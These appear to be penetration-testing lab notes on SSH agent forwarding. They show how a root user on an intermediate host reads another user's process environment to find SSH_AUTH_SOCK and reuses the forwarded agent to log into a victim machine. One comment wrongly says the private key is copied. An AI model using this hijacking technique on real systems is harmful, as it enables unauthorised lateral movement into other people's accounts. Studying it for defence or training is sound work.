# ssh-agent / SSH Agent Forwarding

## Concept

* SSH-Agent is a utility that keeps track of a user's private key and allow them to be used without needing the passphrase
* SSH Agent Forwarding is a mechanism that allows a user to use the SSH-Agent on an intermediate server

## Setup the Environment

Kali -> Intermedia Server -> Victim

```bash
# Copy the private key to intermedia server and Victim, on Kali
$ ssh-copy-id -i ~/.ssh/id_rsa.pub jieliau@intermedia
$ ssh-copy-id -i ~/.ssh/id_rsa.pub offsec@linuxvictim

# Setup ~/.ssh/config on Kali
ForwardAgent yes

# Setup /etc/ssh/sshd_config on intermedia
AllowAgentForwarding yes

# Add private key to ssh-agent
$ ssh-add

# ssh to intermedia server
$ ssh jieliau@intermedia
$ ssh jieliau@linuxvictim # No need passphrase
```

## SSH\_AUTH\_SOCK

If you compromise the elevated privilege (root privilege), you can check the sock file and utilize the SSH\_AUTH\_SOCK environment variable

```bash
# To get the PID of SSH
$ pstree -p jieliau | grep ssh

# Check the environment variable of the process
$ cat /proc/16381/environ
...
SSH_AUTH_SOCK=/tmp/ssh-7OgTFiQJhL/agent.16380

# Utilize the SSH_AUTH_SOCK
$ SSH_AUTH_SOCK=/tmp/ssh-7OgTFiQJhL/agent.16380 ssh-add -l
$ SSH_AUTH_SOCK=/tmp/ssh-7OgTFiQJhL/agent.16380 ssh jieliau@linuxvictim
```
